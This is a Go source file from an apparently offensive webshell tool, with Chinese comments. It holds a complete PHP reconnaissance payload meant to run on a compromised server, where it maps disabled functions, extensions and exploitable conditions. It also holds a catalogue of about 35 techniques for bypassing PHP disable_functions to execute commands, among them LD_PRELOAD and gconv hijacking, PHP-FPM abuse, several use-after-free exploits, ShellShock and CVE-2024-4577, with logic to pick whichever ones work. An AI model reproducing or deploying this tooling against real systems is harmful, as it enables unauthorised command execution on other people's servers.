// Package bypass 是 PHP disable_functions 绕过业务（对等 GUI BypassPanel + web PhpBypassController/BypassLibrary）：
// 先探测目标 PHP 环境（版本 / 禁用函数 / 已加载扩展），再推导可用原语与手法，最后按手法生成 PHP payload 执行命令。
//
// 与 Java 的差异（有意，见 stage8 计划 §3）：
//   - payload 经 RawPayload 原文直发（GUI 的 execRawPhp 语义）；Java web 端点把 PHP 源码当 shell 命令下发不可用。
//   - 个别手法的 eval/assert 内层引号在 Java 里是单引号字面量（实际不插值），Go 版修正为可工作的写法。

package bypass

import (
	"strings"
)

// ProbePHP 是环境探测脚本。
//
// PHP < 8 的 disable_functions 不移除函数定义：function_exists 仍返回 true，而调用被禁
// 函数在老版本（5.2）是 Fatal —— 探测脚本自己就会把请求打成 500。所以先读
// disable_functions 建黑名单，所有函数标记都表示「过了黑名单、真的可调用」。
const ProbePHP = "$__df=','.str_replace(' ','',(string)((function_exists('ini_get'))?@ini_get('disable_functions'):'')).',';" +
	"function __asp_f($n){global $__df;return function_exists($n)&&stripos($__df,','.$n.',')===false;}" +
	"echo '===DISABLED==='.trim($__df,',').'|';" +
	"echo '===BASEDIR==='.((function_exists('ini_get'))?@ini_get('open_basedir'):'').'|';" +
	"echo '===EXTS==='.(__asp_f('get_loaded_extensions')?@implode(',',@get_loaded_extensions()):'').'|';" +
	"echo '===VER==='.(__asp_f('phpversion')?@phpversion():'').'|';" +
	"echo '===OS==='.(__asp_f('php_uname')?@php_uname():'').'|';" +
	"echo '===SAPI==='.(__asp_f('php_sapi_name')?@php_sapi_name():'').'|';" +
	"echo '===SERVER_SW==='.(isset($_SERVER['SERVER_SOFTWARE'])?$_SERVER['SERVER_SOFTWARE']:'').'|';" +
	// putenv 再叠加运行时验证：写进去能读回来才算可用（LD_PRELOAD 依赖它）。
	"$__pu='0';if(__asp_f('putenv')&&__asp_f('getenv')){@putenv('ASPARTAME_PUTENV_T=1');if(@getenv('ASPARTAME_PUTENV_T')==='1'){$__pu='1';}}" +
	"echo '===PUTENV==='.$__pu.'|';" +
	"echo '===APACHE==='.((function_exists('apache_get_modules')||function_exists('apache_setenv'))?'1':'0').'|';" +
	"$__uo='0';if(__asp_f('ini_get')){$__uv=strtolower((string)@ini_get('allow_url_fopen'));if($__uv==='1'||$__uv==='on'||$__uv==='true'){$__uo='1';}}" +
	"echo '===URL_OPEN==='.$__uo.'|';" +
	"echo '===SYSTEM==='.(__asp_f('system')?'1':'0').'|';" +
	"echo '===SHELL_EXEC==='.(__asp_f('shell_exec')?'1':'0').'|';" +
	"echo '===EXEC==='.(__asp_f('exec')?'1':'0').'|';" +
	"echo '===PASSTHRU==='.(__asp_f('passthru')?'1':'0').'|';" +
	"echo '===POPEN==='.(__asp_f('popen')?'1':'0').'|';" +
	"echo '===PROC_OPEN==='.(__asp_f('proc_open')?'1':'0').'|';" +
	"echo '===CREATE_FUNC==='.(__asp_f('create_function')?'1':'0').'|';" +
	"echo '===CALL_USER_FUNC==='.(__asp_f('call_user_func')?'1':'0').'|';" +
	// assert 再叠加运行时验证：zend.assertions=-1 / PHP 8 都不会执行字符串。
	"$__as='0';if(__asp_f('assert')){@assert('$__as=\"1\";');}" +
	"echo '===ASSERT==='.(($__as==='1')?'1':'0').'|';" +
	"echo '===DL==='.(__asp_f('dl')?'1':'0').'|';" +
	"echo '===FOPEN==='.(__asp_f('fopen')?'1':'0').'|';" +
	"echo '===FSOCKOPEN==='.(__asp_f('fsockopen')?'1':'0').'|';" +
	"echo '===TEMPNAM==='.(__asp_f('tempnam')?'1':'0').'|';" +
	"echo '===UNIQID==='.(__asp_f('uniqid')?'1':'0').'|';" +
	"echo '===FILE_PUT==='.(__asp_f('file_put_contents')?'1':'0').'|';" +
	"echo '===FILE_GET==='.(__asp_f('file_get_contents')?'1':'0').'|';" +
	"echo '===CHMOD==='.(__asp_f('chmod')?'1':'0').'|';" +
	"echo '===USORT==='.(__asp_f('usort')?'1':'0').'|';" +
	// GC UAF（Bug #72530）依赖 unserialize 与 gc_collect_cycles。
	"echo '===UNSERIALIZE==='.(__asp_f('unserialize')?'1':'0').'|';" +
	"echo '===GC_COLLECT==='.(__asp_f('gc_collect_cycles')?'1':'0').'|';" +
	"echo '===MAIL==='.(__asp_f('mail')?'1':'0').'|';" +
	"echo '===IMAP==='.(__asp_f('imap_open')?'1':'0').'|';" +
	"echo '===EXPECT==='.(__asp_f('expect_popen')?'1':'0').'|';" +
	"echo '===PCNTL==='.(__asp_f('pcntl_exec')?'1':'0').'|';" +
	"echo '===PCNTL_FORK==='.(__asp_f('pcntl_fork')?'1':'0').'|';" +
	"echo '===PCNTL_WAITPID==='.(__asp_f('pcntl_waitpid')?'1':'0').'|';" +
	// imap_open 注入（CVE-2018-19518）需要 imap.enable_insecure_rsh 未显式关闭，且系统有 ssh/rsh。
	"$__ir='';if(__asp_f('ini_get')){$__ir=strtolower(trim((string)@ini_get('imap.enable_insecure_rsh')));}" +
	"echo '===IMAP_RSH==='.$__ir.'|';" +
	"$__ssh='';if(__asp_f('is_file')){$__ssh='0';foreach(array('/usr/bin/ssh','/bin/ssh','/usr/bin/rsh','/bin/rsh') as $__x){if(@is_file($__x)){$__ssh='1';break;}}}" +
	"echo '===SSH==='.$__ssh.'|';" +
	"echo '===ICONV==='.(__asp_f('iconv')?'1':'0').'|';" +
	"echo '===ERROR_LOG==='.(__asp_f('error_log')?'1':'0').'|';" +
	"echo '===MB_SEND_MAIL==='.(__asp_f('mb_send_mail')?'1':'0').'|';" +
	// FFI 再叠加运行时验证：class_exists 只说明扩展加载，ffi.enable 可能禁止 Web 请求使用。
	"$__ffi='0';if(class_exists('FFI')){try{$__fx=FFI::cdef('int getpid();');if($__fx->getpid()>0){$__ffi='1';}}catch(Throwable $__e){}}" +
	"echo '===FFI==='.$__ffi.'|';" +
	"echo '===COM==='.(__asp_f('class_exists')&&class_exists('COM')?'1':'0').'|';" +
	"echo '===IMAGICK==='.(__asp_f('class_exists')&&class_exists('Imagick')?'1':'0').'|';" +
	// iconv 家族：iconv() 被禁时仍可能通过 iconv_strlen 或 php://filter 触发 gconv 加载。
	"echo '===ICONV_STRLEN==='.(__asp_f('iconv_strlen')?'1':'0').'|';" +
	// UAF 手法依赖的内置类/函数。
	"echo '===JSON==='.(__asp_f('json_encode')?'1':'0').'|';" +
	"echo '===JSOB==='.((__asp_f('interface_exists')&&interface_exists('JsonSerializable'))?'1':'0').'|';" +
	"echo '===SPL==='.((__asp_f('class_exists')&&class_exists('SplFixedArray'))?'1':'0').'|';" +
	"echo '===DATEINT==='.((__asp_f('class_exists')&&class_exists('DateInterval'))?'1':'0').'|';" +
	"echo '===BACKTRACE==='.(__asp_f('debug_backtrace')?'1':'0').'|';" +
	"echo '===STR_SHUFFLE==='.(__asp_f('str_shuffle')?'1':'0').'|';" +
	"echo '===STR_REPEAT==='.(__asp_f('str_repeat')?'1':'0').'|';" +
	"echo '===FILTER_REG==='.(__asp_f('stream_filter_register')?'1':'0').'|';" +
	"echo '===PHP_USER_FILTER==='.((__asp_f('class_exists')&&class_exists('php_user_filter'))?'1':'0').'|';" +
	"echo '===SET_ERR_HANDLER==='.(__asp_f('set_error_handler')?'1':'0').'|';" +
	"echo '===PACK==='.(__asp_f('pack')?'1':'0').'|';" +
	// ShellShock：需要 /bin/sh 指向存在 CVE-2014-6271 的 bash。
	"echo '===READLINK==='.(__asp_f('readlink')?'1':'0').'|';" +
	"$__bs='';if(__asp_f('readlink')){$__l=@readlink('/bin/sh');$__bs=($__l&&stripos($__l,'bash')!==false)?'1':'0';}" +
	"echo '===BASH==='.$__bs.'|';" +
	"echo '===END===';"

// Method 是一种绕过手法（对等 Java BypassLibrary.Method）。
//
// RequiresPrimitive 是面向 UI 展示的主依赖；RequiresAll 是 payload 真正需要的
// 全部原语（例如 eval 类手法内部仍要调用 system）。两者都满足才算可用。
type Method struct {
	ID                string   `json:"id"`
	Label             string   `json:"label"`
	RequiresPrimitive string   `json:"requiresPrimitive,omitempty"`
	RequiresAll       []string `json:"requiresAll,omitempty"`
	Category          string   `json:"category"`
	VersionHint       string   `json:"versionHint"`
	Note              string   `json:"note"`
	// ProbeOnly 表示该手法只探测能力、不能执行命令（不参与自动绕过）。
	ProbeOnly bool `json:"-"`
}

// AllMethods 是全部手法（顺序与 Java 一致；system/exec 是补充的直接执行项）。
var AllMethods = []Method{
	{ID: "m_system", Label: "system", RequiresPrimitive: "system", Category: "direct", VersionHint: "PHP 4+", Note: "未禁用时可直接用"},
	{ID: "m_proc_open", Label: "proc_open", RequiresPrimitive: "proc_open", Category: "direct", VersionHint: "PHP 5.3+", Note: "未禁用时的首选，支持管道与重定向"},
	{ID: "m_shell_exec", Label: "shell_exec", RequiresPrimitive: "shell_exec", Category: "direct", VersionHint: "PHP 5+", Note: "未禁用时可直接用"},
	{ID: "m_exec", Label: "exec", RequiresPrimitive: "exec", Category: "direct", VersionHint: "PHP 4+", Note: "未禁用时可直接用（只捕获 stdout）"},
	{ID: "m_passthru", Label: "passthru", RequiresPrimitive: "passthru", Category: "direct", VersionHint: "PHP 4+", Note: "未禁用时可直接用"},
	{ID: "m_popen", Label: "popen", RequiresPrimitive: "popen", Category: "direct", VersionHint: "PHP 4.3+", Note: "未禁用时可直接用"},
	{ID: "m_backtick", Label: "反引号运算符", RequiresPrimitive: "shell_exec", Category: "direct", VersionHint: "全部版本", Note: "shell_exec 的语法糖形式，极少被单独列入 disable_functions"},
	{ID: "m_preg_e", Label: "preg_replace /e", RequiresPrimitive: "preg_replace", RequiresAll: []string{"system"}, Category: "eval", VersionHint: "PHP 5.x ~ 7.0", Note: "把命令塞进替换串，由 /e 修饰符当 PHP 代码执行；内部仍调用 system()"},
	{ID: "m_preg_cb", Label: "preg_replace_callback + create_function", RequiresPrimitive: "create_function", RequiresAll: []string{"system"}, Category: "eval", VersionHint: "PHP < 8.0", Note: "/e 不可用时的替代：create_function 生成函数体再回调；内部仍调用 system()"},
	{ID: "m_assert", Label: "assert() 字符串求值", RequiresPrimitive: "assert", RequiresAll: []string{"system"}, Category: "eval", VersionHint: "PHP < 8.0（7.2+ 弃用）", Note: "PHP 8 起不再对字符串求值，zend.assertions=-1 时也不生效；内部仍调用 system()"},
	{ID: "m_cufa", Label: "call_user_func_array", RequiresPrimitive: "call_user_func", RequiresAll: []string{"system"}, Category: "eval", VersionHint: "PHP 5.4+", Note: "把 system 之类放进数组里调用"},
	{ID: "m_usort", Label: "usort 回调注入", RequiresPrimitive: "create_function", RequiresAll: []string{"system", "usort"}, Category: "eval", VersionHint: "PHP < 8.0", Note: "利用 usort 的回调参数执行代码（只执行一次）"},
	{ID: "m_eval", Label: "eval() 直接求值", RequiresPrimitive: "eval", RequiresAll: []string{"system"}, Category: "eval", VersionHint: "全部版本", Note: "最朴素的一条；内部仍调用 system()"},
	{ID: "m_ffi", Label: "FFI → libc popen()", RequiresPrimitive: "ffi", Category: "ext", VersionHint: "PHP 7.4+ / 需启用 FFI", Note: "FFI::cdef 调 libc popen 捕获命令输出，不依赖任何被禁函数；popen 不可用时退回 system + 临时文件"},
	{ID: "m_dl", Label: "dl() 加载扩展后调用", RequiresPrimitive: "dl", Category: "ext", VersionHint: "PHP < 8.0 (8+ 需 enable_dl)", Note: "加载 .so 再调其中的函数，扩展需预先上传"},
	{ID: "m_ldpreload", Label: "putenv + LD_PRELOAD 劫持", RequiresPrimitive: "putenv", Category: "mem", VersionHint: "Linux / CGI 模式", Note: "上传 .so 后用 LD_PRELOAD 覆盖 system()；触发走 error_log/mail，需 putenv 可用"},
	{ID: "m_modcgi", Label: "Apache Mod CGI", Category: "cgi", VersionHint: "Linux / Apache + mod_cgi", Note: "写 .htaccess 与 CGI 脚本再经 HTTP 取回输出；用完自动清理本次文件；putenv 被禁时可用"},
	{ID: "m_fpm", Label: "PHP-FPM / FastCGI", RequiresPrimitive: "fsockopen", Category: "fpm", VersionHint: "Linux / PHP-FPM", Note: "经本地 FastCGI 用 PHP_ADMIN_VALUE 覆盖 sendmail_path，再触发 error_log 执行命令；putenv 被禁时可用"},
	{ID: "m_fpm_ext", Label: "FastCGI 加载恶意扩展（FuckFastCGI）", RequiresPrimitive: "fsockopen", Category: "fpm", VersionHint: "Linux / PHP-FPM + 与目标 ABI 匹配的扩展 .so", Note: "经 FastCGI 的 PHP_ADMIN_VALUE 设置 extension_dir/extension 加载扩展，调用 hello_world() 执行命令；需自行上传扩展 .so"},
	{ID: "m_expect", Label: "expect_popen", RequiresPrimitive: "expect_popen", Category: "ext", VersionHint: "Linux / 启用 expect 扩展", Note: "在 PTY 中执行命令并读取输出；不依赖 system 等被禁命令函数"},
	{ID: "m_gcuaf", Label: "PHP 7 GC UAF（Bug #72530）", RequiresPrimitive: "gc_collect_cycles", RequiresAll: []string{"unserialize"}, Category: "mem", VersionHint: "PHP 7.0 ~ 7.3 / Linux 64 位", Note: "unserialize + gc_collect_cycles 触发析构器 UAF，改写 zif_system 的 handler 后执行命令；不需要被禁函数"},
	{ID: "m_jsonuaf", Label: "PHP 7 Json Serializer UAF", RequiresPrimitive: "json_encode", RequiresAll: []string{"json_serializable", "spl_fixed_array", "date_interval"}, Category: "mem", VersionHint: "PHP 7.1 ~ 7.3（7.2 < 7.2.19 / 7.3 < 7.3.6）", Note: "json_encode + JsonSerializable 触发 UAF，定位 zif_system 的 handler 后执行命令"},
	{ID: "m_btuaf", Label: "PHP 7 Backtrace UAF", RequiresPrimitive: "debug_backtrace", RequiresAll: []string{"str_shuffle", "str_repeat"}, Category: "mem", VersionHint: "PHP 7.0 ~ 7.4（7.3 < 7.3.15 / 7.4 < 7.4.3）", Note: "debug_backtrace 返回已释放变量的引用触发 UAF，定位 zif_system 的 handler 后执行命令"},
	{ID: "m_filteruaf", Label: "PHP 7/8 php://filter UAF（Bug #54350）", RequiresPrimitive: "stream_filter_register", RequiresAll: []string{"php_user_filter", "pack", "str_shuffle", "str_repeat"}, Category: "mem", VersionHint: "PHP 7.0 ~ 8.0（7.4 < 7.4.26 / 8.0 < 8.0.13）", Note: "用户流过滤器回调里制造悬空字符串，伪造 Closure 的 handler 为 zif_system 执行命令；不需要被禁函数"},
	{ID: "m_concat", Label: "PHP 7.3~8.1 字符串拼接 UAF（Bug #81705）", RequiresPrimitive: "set_error_handler", RequiresAll: []string{"pack", "str_shuffle", "str_repeat"}, Category: "mem", VersionHint: "PHP 7.3 ~ 8.1（8.2+ 模块 API 不匹配）", Note: "利用数组/字符串扩容后的悬空 HashTable 字符串，伪造 Closure 的 handler 为 zif_system 执行命令"},
	{ID: "m_shock", Label: "ShellShock（CVE-2014-6271）", RequiresPrimitive: "putenv", Category: "mem", VersionHint: "Linux / /bin/sh 指向存在漏洞的 bash", Note: "putenv 注入恶意 bash 函数，error_log/mail 触发 sendmail 链执行命令"},
	{ID: "m_iconv", Label: "iconv / gconv-modules 劫持", RequiresPrimitive: "putenv", Category: "mem", VersionHint: "Linux / 需可写目录与 .so", Note: "上传 gconv 模块与 gconv-modules，putenv GCONV_PATH 后触发 iconv 加载恶意 .so"},
	{ID: "m_iconv1", Label: "iconv bypass 1（iconv_strlen）", RequiresPrimitive: "putenv", RequiresAll: []string{"iconv_strlen"}, Category: "mem", VersionHint: "Linux / iconv() 被禁但 iconv_strlen 可用", Note: "与 iconv 同原理，优先经 iconv_strlen 触发 gconv 加载"},
	{ID: "m_iconv2", Label: "iconv bypass 2（php://filter）", RequiresPrimitive: "putenv", RequiresAll: []string{"file_get_contents"}, Category: "mem", VersionHint: "Linux / iconv() 与 iconv_strlen 均被禁", Note: "通过 php://filter/convert.iconv 触发 gconv 加载，不依赖 iconv()/iconv_strlen"},
	{ID: "m_com", Label: "COM 组件（WScript.Shell）", RequiresPrimitive: "com", Category: "ext", VersionHint: "Windows / 需启用 COM 扩展", Note: "new COM('WScript.Shell')->Exec 执行 cmd.exe，不依赖任何被禁命令函数"},
	{ID: "m_cve20244577", Label: "Windows PHP-CGI 参数注入（CVE-2024-4577）", RequiresPrimitive: "fsockopen", Category: "cgi", VersionHint: "Windows PHP-CGI < 8.1.29 / 8.2.20 / 8.3.8", Note: "用 %ADd 注入 -d 参数，经 auto_prepend_file=php://input 执行命令；系统代码页为中日韩时成功率更高"},
	{ID: "m_imagick", Label: "ImageMagick（ImageTragick）", RequiresPrimitive: "imagick", Category: "ext", VersionHint: "需 Imagick 扩展 / MVG delegate 未受限", Note: "构造 MVG 的 fill url(...|命令) 注入 delegate，命令输出重定向到临时文件"},
	{ID: "m_pcntl", Label: "pcntl_exec", RequiresPrimitive: "pcntl_exec", RequiresAll: []string{"pcntl_fork", "pcntl_waitpid"}, Category: "ext", VersionHint: "Linux / 启用 pcntl 扩展", Note: "fork 子进程后用 pcntl_exec 启动 /bin/sh 执行命令，输出写入临时文件；不依赖任何被禁的命令函数"},
	{ID: "m_imap", Label: "imap_open 注入（CVE-2018-19518）", RequiresPrimitive: "imap_open", Category: "ext", VersionHint: "Linux / imap 扩展 + imap.enable_insecure_rsh=1", Note: "把 -oProxyCommand 注入 mailbox，imap_open 经 ssh/rsh 执行命令；输出写入临时文件"},
	{ID: "m_procmem", Label: "/proc/self/mem 改写 GOT", RequiresPrimitive: "fopen", Category: "mem", VersionHint: "Linux", Note: "本地提权思路，远程 Webshell 场景通常不可行", ProbeOnly: true},
}

// MethodByID 按 id 取手法；不存在返回 nil。
func MethodByID(id string) *Method {
	for i := range AllMethods {
		if AllMethods[i].ID == id {
			return &AllMethods[i]
		}
	}
	return nil
}

// ParseMarkers 解析 ===NAME===value| 形式的环境探测输出。
func ParseMarkers(raw string) map[string]string {
	out := map[string]string{}
	i := 0
	for i < len(raw) {
		start := strings.Index(raw[i:], "===")
		if start < 0 {
			break
		}
		start += i
		nameEnd := strings.Index(raw[start+3:], "===")
		if nameEnd < 0 {
			break
		}
		nameEnd += start + 3
		name := raw[start+3 : nameEnd]
		valEnd := strings.IndexByte(raw[nameEnd+3:], '|')
		var val string
		if valEnd < 0 {
			val = raw[nameEnd+3:]
			i = len(raw)
		} else {
			valEnd += nameEnd + 3
			val = raw[nameEnd+3 : valEnd]
			i = valEnd + 1
		}
		out[name] = val
	}
	return out
}

// WorkingPrimitives 依探测结果推导可用原语集合（对等 Java probe 逻辑）。
func WorkingPrimitives(fields map[string]string) []string {
	var out []string
	add := func(v string) {
		if v != "" {
			out = append(out, v)
		}
	}
	for _, p := range []struct{ marker, primitive string }{
		{"SYSTEM", "system"},
		{"SHELL_EXEC", "shell_exec"},
		{"EXEC", "exec"},
		{"PASSTHRU", "passthru"},
		{"POPEN", "popen"},
		{"PROC_OPEN", "proc_open"},
		{"PUTENV", "putenv"},
		{"FOPEN", "fopen"},
		{"FSOCKOPEN", "fsockopen"},
		{"TEMPNAM", "tempnam"},
		{"UNIQID", "uniqid"},
		{"CREATE_FUNC", "create_function"},
		{"CALL_USER_FUNC", "call_user_func"},
		{"ASSERT", "assert"},
		{"FFI", "ffi"},
		{"DL", "dl"},
		{"USORT", "usort"},
		{"UNSERIALIZE", "unserialize"},
		{"GC_COLLECT", "gc_collect_cycles"},
		{"FILE_PUT", "file_put_contents"},
		{"FILE_GET", "file_get_contents"},
		{"CHMOD", "chmod"},
		{"ICONV", "iconv"},
		{"ICONV_STRLEN", "iconv_strlen"},
		{"JSON", "json_encode"},
		{"JSOB", "json_serializable"},
		{"SPL", "spl_fixed_array"},
		{"DATEINT", "date_interval"},
		{"BACKTRACE", "debug_backtrace"},
		{"STR_SHUFFLE", "str_shuffle"},
		{"STR_REPEAT", "str_repeat"},
		{"FILTER_REG", "stream_filter_register"},
		{"PHP_USER_FILTER", "php_user_filter"},
		{"SET_ERR_HANDLER", "set_error_handler"},
		{"PACK", "pack"},
		{"PCNTL", "pcntl_exec"},
		{"PCNTL_FORK", "pcntl_fork"},
		{"PCNTL_WAITPID", "pcntl_waitpid"},
		{"IMAP", "imap_open"},
		{"EXPECT", "expect_popen"},
		{"READLINK", "readlink"},
		{"COM", "com"},
	} {
		if fields[p.marker] == "1" {
			add(p.primitive)
		}
	}
	for _, k := range []string{"MAIL", "ERROR_LOG", "MB_SEND_MAIL", "IMAGICK", "BASH"} {
		if fields[k] == "1" {
			add(strings.ToLower(k))
		}
	}
	// eval 是语言结构；preg_replace /e 只在 PHP < 7.0 存在。
	// 版本未知时不能假定存在，否则 UI 会把 m_preg_e 误报为可用。
	out = append(out, "eval")
	if v := strings.TrimSpace(fields["VER"]); v != "" && VersionLessThan(v, "7.0") {
		add("preg_replace")
	}
	return out
}

// RequiredPrimitives 返回手法依赖的全部原语（主依赖在前）。
func RequiredPrimitives(m Method) []string {
	out := make([]string, 0, 1+len(m.RequiresAll))
	if m.RequiresPrimitive != "" {
		out = append(out, m.RequiresPrimitive)
	}
	out = append(out, m.RequiresAll...)
	return out
}

// MethodAvailable 判断手法依赖的原语是否全部可用。
func MethodAvailable(m Method, has map[string]bool) bool {
	for _, p := range RequiredPrimitives(m) {
		if !has[p] {
			return false
		}
	}
	return true
}

// ResolveCandidates 依可用原语推导候选手法。
func ResolveCandidates(working []string) []Method {
	has := map[string]bool{}
	for _, w := range working {
		has[w] = true
	}
	var out []Method
	for _, m := range AllMethods {
		if MethodAvailable(m, has) {
			out = append(out, m)
		}
	}
	return out
}
